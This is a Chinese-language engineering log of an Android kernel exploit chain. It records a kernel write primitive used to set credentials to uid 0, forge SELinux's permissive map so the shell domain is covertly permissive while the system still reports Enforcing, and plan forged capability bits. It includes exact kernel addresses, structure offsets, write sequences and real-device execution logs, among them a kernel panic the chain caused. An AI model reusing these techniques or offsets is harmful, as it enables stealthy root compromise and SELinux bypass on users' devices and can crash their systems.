  `kexec/devmem/proc_kcore/kprobes/user_ns` 未开、持久化不可得、策略不可改写）。最高可达用户态：
  A1（已真机）= uid 0 + shell 域；A2（**新候选，未验证**）= 伪装 permissive；A3（未验证）= fake cred
  满 caps。
- **新发现（设备 `Image-hma` 反汇编核实）**：
  - `avc_denied` 设备 `0xffffff8008809a44`：`selinux_enforcing` 是编译期常量 1（无符号、无变量）；
    `ldrb w11,[x7,#16]; tbnz w11,#0` → `avd->flags & AVD_FLAGS_PERMISSIVE(1)` 则 `avc_update_node`
    并返回 0。
  - `security_compute_av` 设备 `0xffffff8008820c48`（`security_compute_av_user` `0xffffff8008821a00`
    同）：读 `policydb+0x1d0`（`permissive_map.highbit`）与 `policydb+0x1c8`（`permissive_map.node`），
    按 `node->startbit + 384` 做位测试，命中则 `avd->flags |= 1`。
  - `policydb`（设备链接 `0xffffff800b9be4f8`）在可写 `.bss`；`permissive_map` 为空（node=NULL,
    highbit=0），不在 `selinux_pool` RO 池内。伪造方案：S 页预置 `ebitmap_node`（`next=0`,
    `startbit=1142`），W1 `gl_write(&permissive_map.node, S+0x800)`（`__rb_change_child` 附带写
    `S+0x808 = maps[0] = &permissive_map.node`，其 bit20=1（设备 `0xffffff800b9be6c0` low21=0x1be6c0；
    QEMU `0xffffff800a94d790` low21=0x14d790）→ 命中 `1142+20=1162=shell`），W2
    `gl_write(&permissive_map.highbit, S+0x400)`（highbit=低32位物理地址 ≥0x80000）。用空闲 pair 7/8，
    无需扩 GL_PAIR_COUNT。AVC 旧缓存拒绝节点需 `avc_cache_threshold=0`（第 3 笔，需 pair 11→12 并
    重排 PRV 0x700）或只用未缓存 tclass；policy reload 时 `ebitmap_destroy` 对 S 页 `try_free` 风险
    （正常不可达）。
- A3 fake cred：S 页 900.. 预置 168B cred（全 caps、security=S+tsec(sid 1162)、user/root_user、
  user_ns/init_user_ns、group_info/init_groups 均 link+slide），W3/W4 `gl_write(task+0x7B0/0x7A8,
  S+0x900)`；附带写会污染 cred+8（gid/suid），需第 5 笔 zero8 清回 → 总 pair 需求 14，模板重排到
  0xB00/0xC00。未实施。
- 证据级别：仅反汇编 + 源码 + 设备 sepolicy 解析（CIL 无 permissive、无 load_policy/setenforce
  allow、shell 无 capability allow、init 无 sys_ptrace 等）；**未改代码、未 QEMU/真机验证**、
2026-12-28 adb 无设备。完整报告 `work/diag/shizuku/REPORT-TEMP-ROOT-EQUIVALENCE.md`。

## 九·三十九、★★★ **A2（伪装 SELinux permissive）真机首次成功** + sink-lock 修复首次真机复验（2026-12-29 20:30–20:34）

- **授权与门**：用户明确授权全部真机写操作；**两名独立审查 ACCEPT**（机制正确性 / 安全与就绪性，
  各两轮 + 最终确认，结论见 `handoff/RUNBOOK-SHIZUKU-ROUTE-A-PERM.md` §8）；
  QEMU 门 `work/diag/shizuku/logs/routeA-perm-qemu-r2.log` → `check-routeA-perm-log.py`
  **RESULT: PASS**（walk/sink-lock/sched_setattr/waiter-armed 各 11、两条 `W1/W2 begin`、
  `W1=0 W2=0`、`CLEANUP(bootid-restore)`、0 panic/ABORT/PAIR-REUSE）；
  真机预检 `work/tmp/routea-perm-precheck-final.out` **RESULT: PASS**。
- **二进制**：`work/diag/shizuku/build/ghostlock-dev-routeA-perm`
  sha256 `9430baa9021af644da2dbc27ae724f0e033c93709719dbcfc0c447e661002aa2`（1,359,136 B）。
  **12-27 pin 的 `cb503baf…`/`da7332ea…` 本轮未能逐字节复现**（git HEAD 原始源码在**两个不同构建目录**
  重编得设备 `8c2edfd5…`/`1895f82f…`、QEMU `dc6486df…`/`4b8fd16b…`——同一源码换目录即换 sha
  ⇒ `-g` 的 DWARF 嵌入构建目录 `comp_dir` 与行号，跨目录/跨源码不可逐字节比较；
  工具链 `Buildroot 2020.02-00011-g7ea8a52 gcc 8.4.0`）⇒ 本次 sink-lock
  复验是**源码同一性**验证；A2 改动对未加宏构建为**语义 no-op**（逐节比对仅 `.debug_*` 不同，
  `.text/.rodata/.data` 逐字节一致）。
- **环境**：fresh boot `boot_id a7cf6208-0a54-4259-97af-2382fc95a501`（`reboot,adb` /
  `normal:COLDBOOT`）；清旧 `.gl-boot-once`；塑形 `memhold 160000`
  （`MEMHOLD pid=7955 free=159974 target=160000 held=192359 zone=DMA`）；预检关键门
  DMA free 158609、cma 33、hh 0、F4k 0、mm_struct 360/36/8、affinity 2/5/4 exact、gl sha 一致。
  本轮**未使用 r6fill**（free_p 307k < 390000）；12-26 的陈旧 `r6fill-r6.log` 已重命名为
  `r6fill-r6.log.stale-2026-12-26`（预检的 r6fill 检查为可选分支）。
- **执行**（`2026-12-29T20:30:07+08:00` 启动 `setsid ./gl 0xffffffc000000000 0xffffffc080000000`）：
  - `+78.1s [ks] MM_LEAKED=0xffffffef8a8fad80`；`+228.9s [probe] … WRITE-LANDED`；
    `+228.9s SLIDE-CHAIN slide=0x1ad3000000`
  - `+229.7s HKIP-PID0-VERIFY: pid bytes 00000000 rc=0 -> PASS`
  - `+230.6s [route-a] oracle task->cred rc=0 … cred=0xfffffff00c0c3780`
  - `+231.8s [route-a] cred zero8 uid+gid=0 sgid+euid=0 egid+fsuid=0`
  - `+231.9s B_PROOF_MARKER stage=1 uid=0 euid=0 gate_fd=4 gate_errno=0`；
    child `Uid: 0 0 2000 0` / `Gid: 0 0 0 2000` / `CapEff=0` / `CapBnd=00000000000000c0`
  - `+231.8s [shizuku] B: cloned child pid=17952` → `starter reaped status=0 exited=1 code=0 … exec_errno=0`
  - **A2（新增）**：`+231.9s [route-a-perm] W1 begin target=0xffffff9ade9be6c0 value=0xffffffef8a8f8800`；
    `+232.3s [route-a-perm] W2 begin target=0xffffff9ade9be6c8 value=0xffffffef8a8f8880`；
    `+232.7s [route-a-perm] pdb=0xffffff9ade9be4f8 node=0xffffffef8a8f8800 value=0xffffffef8a8f8880 startbit=1098 maps1=0xffffffffffffffff W1=0 W2=0`
    （`pdb` = 设备链接 `0xffffff800b9be4f8` + slide `0x1ad3000000`；`highbit` = low32(value) = `0x8a8f8880` ≫ 1225，无 `WARN highbit`）
  - `+233.1s CLEANUP(bootid-restore): boot_id data -> 0xffffffef8a8f8700 rc=0; parking for ever`
  - 计数：walk completed / sink-lock / waiter-armed / sched_setattr 各 **11**（Route A 9 + A2 2）；
    禁止项（panic/BUG/ABORT/PAIR-REUSE/CHAIN-FAIL/REFUSE）**0**。
- **A2 生效证据（决定性）**：
  - 正证（新鲜三元组）：`ls -ld /data/system/dropbox` → `drwx------ 2 system system 122880 … rc=0`；
    审计 `avc: denied { getattr } … tcontext=u:object_r:dropbox_data_file:s0 tclass=dir `**`permissive=1`**
    —— 策略仍判 denied，但因**源 type** 命中伪造 `permissive_map` 而放行。
  - 缓存对照：`ls -l /data/system/packages.list`（before 探针已打成缓存拒绝）→ **rc=0**，审计同为 `permissive=1`
    ⇒ 该缓存节点在运行期被 `avc_reclaim_node` 回收后重算（"仍被拒"的预测未成立；此路径**不涉及**
    policy 读，无越界写风险）。
  - DAC 阴性对照：`head -c 1 /data/system/users/0/settings_secure.xml` → **rc=1**（0600 system）⇒ A2 不绕过 DAC。
  - 伪装：`getenforce=Enforcing`；`/proc/self/attr/current=u:r:shell:s0`；`id` 仍 `uid=2000(shell)`。
  - 时序：A2 落地**前**的 shell 源拒绝全部 `permissive=0`（`gl` 读 proc_misc、`libshizuku.so` 写
    `cgroup.procs`、`shizuku_server` 读 prop / 写 dalvikcache），**后**全部 `permissive=1`。
- **Shizuku 侧**：`gl-shizuku.log` → `info: shizuku_server pid is 17953` / `info: shizuku_starter exit with 0`
  （含非致命 `warn: can't switch cgroup`）；`shizuku_server` pid 17953 属主 **root**、`Uid: 0 0 0 0`、
  `Gid: 0 0 0 0`、`CapEff=0`、`CapBnd=0xc0`、`ctx=u:r:shell:s0`；logcat
  `Shizuku: start_server → child → exec app_process`、
  `Service: send binder to user app moe.shizuku.privileged.api`（×2）；
  proof `/data/local/tmp/proof-uid0.txt` = `MARK_UID0 uid=0 euid=0 pid=8985`（root:shell，32 B）。
- **host 证据**：`work/logs/dev-routea-perm-1.{raw,log,capture.out}`（raw 15,554 B / log 21,606 B）。
- **sink-lock 复验（观察窗口）**：host capture 持续到 `+1935.5s`；最终快照 `2026-12-29T21:03:05+08:00`
  （uptime 2842.97 s，A2 落地后约 29 分钟，已越过 12-26 panic 的时间窗）：`getenforce=Enforcing`、
  `boot_id` 仍为 C4 设计的 `00000000-0000-0000-6823-66de9affffff`、boot history 首项仍是本次
  `reboot,adb,1798546546`（**无新增 `kernel_panic`**）、`resettype=normal:COLDBOOT`、park 进程
  7955/8063/8985/17953 全部存活、host 禁止项 0；线程 `gl` 1×S / `glown` 11×S / `glwait` 11×R
  （`glwait` `stime=0`、`minflt` 恒定 ⇒ 纯用户态自旋、零 syscall）；A2 仍生效（`dropbox`/`packages.list`
  rc=0，审计 `permissive=1`）。主动灭屏/唤醒：`keyevent 224` 无效果，`keyevent 26` 使
  `mGlobalDisplayState=ON`（`mWakefulness` 仍 `Asleep`）后约 30 s 自动回 `OFF`。
  **sink-lock 复验是部分的**：`suspend_stats` 全程 `success=0 fail=0`（`failed_freeze`/
  `last_failed_step` 空），而 `mHalAutoSuspendModeEnabled=true`、两个 suspend blocker 均未持有、
  灭屏 >30 分钟 ⇒ **本 boot 内核从未发起 suspend**，12-26 的 freezer 触发路径**未在真机重放**
  （shell 无权写 `/sys/power/state`（`system:system 0660`）、`dumpsys suspend_control` 被厂商拦）。
- **收尾**：`21:04:55`（uptime 2952.94 s）`adb reboot` → `21:05:40` 回来（uptime 28.73 s），新
  `boot_id 24c5e1ea-d93f-4afc-a0ed-553d0a9f65ab`。**关机阶段如期 panic**：
  `sys.boot.reason=kernel_panic,attempted_to_oomd_the_idle_task!`、`resettype=abnormal:AP_S_PANIC`、
  history 新首项 `kernel_panic,attempted_to_oomd_the_idle_task!,1798549515`。**机制（与 A2 无关）**：
  pstore `console-ramoops-0`（524,276 B）记录 `[2965.629577s][pid:0,cpu4,<B 的 comm>] PC is at panic+0x70/0x4e4`
  与 `Kernel panic - not syncing: Attempted to kill the idle task!`，`Kernel Offset: 0x1ad3000000`
  与本轮 slide 一致；panic 上下文 pid=0 且 comm 与 `/proc/8985/comm` 同一串乱码 ⇒ 被 Route A 清零
  `task->pid` 的 victim 任务 B 在关机 teardown 被杀 ⇒ `do_exit()` 命中 `kernel/exit.c:784-785`
  `if (unlikely(!tsk->pid)) panic("Attempted to kill the idle task!")`。重启后 `getenforce=Enforcing`、
  `dropbox`/`packages.list` 探针 **rc=1**（A2 已失效，审计恢复 `permissive=0`）、exploit 进程全部消失；
  `/data/local/tmp/.gl-boot-once`（1 B，20:33）仍在 ⇒ 下次运行前必须清 marker。
- **未验证 / 残余**：shell type 值（1162 为报告反推值，仓库内不可证；实现用宽窗口 1137..1225 覆盖）；
  `kshield_chk_sel_write_load()` 语义（reload 直通为待证假设）；A2 后 `permissive_map.node` 指向 S 页，
  **窗口内禁止读 `/sys/fs/selinux/policy`**（`ebitmap_write` 序列化伪造 map 会越界写 36 B、
  `plm->len` 膨胀导致越界读 36 B，约 0.9% 跨 vmalloc guard page）；天花板：DAC 仍生效、
  `CAP_*`/mount/ptrace 需 A3、无内核模块/持久化。
- 手册：`handoff/RUNBOOK-SHIZUKU-ROUTE-A-PERM.md`；实现说明：`work/diag/shizuku/PLAN-A2-PERMISSIVE.md`。

---

## 九·四十、A3 计划修订（S12）与计划级独立审查（2026-12-30/31，**离线只读**，未实现）

- **结论**：`work/diag/shizuku/FIX-DESIGN-A3-BB.md` 的 `A3 状态 = BLOCKED` **只对该文件当时已否决的
  D2（S 页 fake cred）与 D4（`init_cred`）成立**，该标记不正确，已于 2026-12-30 加 superseding 注记；
  现行唯一计划为 `work/diag/shizuku/PLAN-A3-FAKECRED.md`（S12 v4，984 行 / 101204 B /
  sha256 `b1c38fc2c3e0324ad8604ae8a5fca0a396d9740b4c37b5b36efa3a15868fe2c1`）。**本轮只做只读核查与文档修订：
  未改任何代码、未构建、未跑 QEMU、未做任何真机操作。**
- **S12 的核心推导（源码/镜像复核）**：
  1. `gl_write(l,t,target,value)`（`work/diag/shizuku/src/glstage.c:1225-1230`）→ `__rb_erase_augmented`
     `(!child)` 分支：主写 `*(target)=value`；**`value` 会被按 `(value&~3)+8` 写、`+16` 读**
     （`include/linux/rbtree_augmented.h:134-144,189-198`）⇒ 两条硬约束：value 必须内核已映射（`CONFIG_ARM64_PAN=y`）、
     `(value&~3)+8/+16` 必须安全。D2 的绝对指针 fake cred（需 slide）与 `gl_write` 写指针必毁 `P+8` 由此成立（D2 否决）。
  2. **S12 取 `value = S + 0x9C7`（自有页地址）**：主写 `*(cred+56) = S+0x9C7`（`cap_effective`，`struct cred` 168 B、
     `cap_eff@0x38`，`include/linux/cred.h:114-170`）；附带写/读落 `S+0x9CC/S+0x9D4`（自有页空闲尾）⇒ 无 slide、无全局对象写、
     无伪造对象生命周期，B 的真实 slab cred 且 `tsec` 不动 ⇒ 保持 `u:r:shell:s0`。
  3. `cap[0]=low32(S)+0x9C7`：`S` 页对齐 ⇒ **低 12 位 = 0x9C7 确定** ⇒ 置位 `{0,1,2,6,7,8,11}` =
     `CAP_CHOWN/CAP_DAC_OVERRIDE/CAP_DAC_READ_SEARCH/CAP_SETGID/CAP_SETUID/CAP_SETPCAP/CAP_NET_BROADCAST`；
     `S` 在线性映射（39-bit VA：`PAGE_OFFSET=0xffffffc000000000`，`arch/arm64/include/asm/memory.h:66-70`）⇒
     `cap[1]=0xffffffXX`（`XX∈0xc0..0xff`）⇒ bit38..63 恒置、bit32..37 随 S；`cap[0]` bit12..31 随 `low32(S)>>12`。
     **39 位满 caps（`0x7fffffffff`）构造上不可达**（`cap[0]` 只有低 12 位可控）；`cap_valid()` 上限
     `CAP_LAST_CAP=CAP_PERF_EVENT=38`（`include/uapi/linux/capability.h:367-373`）。
  4. **写序列 13 对 / 13 walk**：A1/A2 已验证的 11 笔（`PROBE`10 → `WRITE1`0 → `HKIP_ORACLE`6 → `HKIP_PID_ZERO`1 →
     `CRED_ORACLE`2 → `CRED_UID`3 → `CRED_SGID`4 → `CRED_EGID`5 → `PERM_W1`7 → `PERM_W2`8 → `CLEANUP`9）全部保留，
     新增 `CRED_EFF`(pair 11) 与 `PERM_W1B`(pair 12，`gl_write_zero8(S+0x808)` 清 `PERM_W1` 附带写对 `nodeB.maps[0]`
     的污染)；`GL_PAIR_COUNT` 11→13 ⇒ pair 区 `[0x160,0x7E0)`，PRV/bootid scrub 槽 `S+0x700 → S+0x7E0`（6 处引用）；
     `nodeB@0x800`、value 槽 `0x880`、模板 `0xA00` 与 A2 逐字节同形；`CRED_ORACLE` 保持 `task+0x7B0`（`task->cred`，
     附带写落 `comm`），**禁止** `task+0x7A8`（附带写会毁 `task->cred`）。所有 S12 布局/代码增量用
     `#ifdef GL_CHAIN_ROUTE_A_S12` 条件化，保证非 S12 构建非调试节逐字节一致。
  5. **窗口**：`nodeB` `startbit=1098`、`maps[1]=~0`、`maps[0]` 被 `PERM_W1B` 清 0（A2 实际带污染：`pdb+0x1c8` 位型
     额外放行 `servicemanager(1157)/sgdisk(1159)/shared_relro(1161)`，共 39 个 domain）⇒ S12 正位严格 `S..S+63`
     = 36 个 domain（`kernel=786`/`init=773` 不放行）；`ebitmap_write` 由 A2 的 3 组/+36 B 降为 **2 组/+24 B**
     （`ss/ebitmap.c:484-557`）；`W1→W1B` 中间态 `highbit=0` 不可被读者观察到（`ebitmap_get_bit` 首行早退）。
  6. **P1 判别力**：`shell→capability` 策略掩码 = `0x0`（四份 CIL 重建 v31 复核）；A3 之前 shell `cap_effective=0`
     ⇒ `security_capable` 的 `call_int_hook` 被 commoncap `-EPERM` 短路（`security/security.c:210-222,277-281`）、
     `security_vm_enough_memory_mm` 在 `cap_vm_enough_memory` 返回 0 时 break（`:322-327`）、`has_cap_mac_admin()`
     先被 `cap_capable()` 拒（`hooks.c:3181-3186`）⇒ 正常路径不建 capability AVC 旧节点；唯一直接调用
     `selinux_file_ioctl` 的 `KDSKBENT/KDSKSENT`（`hooks.c:3561-3564`）只会致假 FAIL（EACCES），不会假 PASS。
- **独立审查（计划级）**：两名独立审查员（机制 `ReviewerS12Mech` / 安全与就绪性 `ReviewerS12Safe`）审
  `PLAN-A3-FAKECRED.md` 三轮：
  - 第 1 轮 pin `71a2ff32…`（906 行/90808 B）：**双 REJECT** — 阻断：QEMU checker 要求 `ctx=u:r:shell:s0`
    （`ss_initialized=0` 时 `security_sid_to_context_core` 返回 `initial_sid_to_string[1]="kernel"`，
    `ss/services.c:1297-1311` ⇒ 假 FAIL）；Phase 1 门 2（非 S12 逐字节一致）与无条件改 header 布局矛盾；
    `GL_PERM_SHELL_TYPE` 未定义致 PERMISSIVE 构建失败；S12 写块与旧 A2 块共用 pair 7/8 的宏条件歧义。
  - 第 2 轮 pin `42f6aba3…`（958 行/97707 B）：**双 ACCEPT**（阻断全闭合；列非阻断 nit）。
  - pin 确认轮 pin `cfc7e49d…`（969 行/98489 B）：**双 ACCEPT**（并指出 `cap[1]` 高 32 位按 39-bit VA 线性映射
    应为 `XX∈0xc0..0xff ⇒ bit38..63 恒置位、bit32..37 随 S`，已更正）。
  - 终稿 pin `b1c38fc2…`（984 行/101204 B）：**双 ACCEPT**（仅位域表述更正 + 计划 §13 评审记录，无机制改动）。
  - 计划级 ACCEPT **只覆盖计划文本**，不替代 Phase 3：实现后须对实际 diff + 4 个产物 sha256 + QEMU `RESULT: PASS`
    日志重新取得两名独立审查 ACCEPT（计划 §6 Phase 3）。
- **边界/未执行**：无代码改动、无构建、无 QEMU、无真机；计划的实现与门见 `PLAN-A3-FAKECRED.md` §5/§6/§7；
  blocked 标记纠正见 `FIX-DESIGN-A3-BB.md` 顶部/底部 superseding 注记。
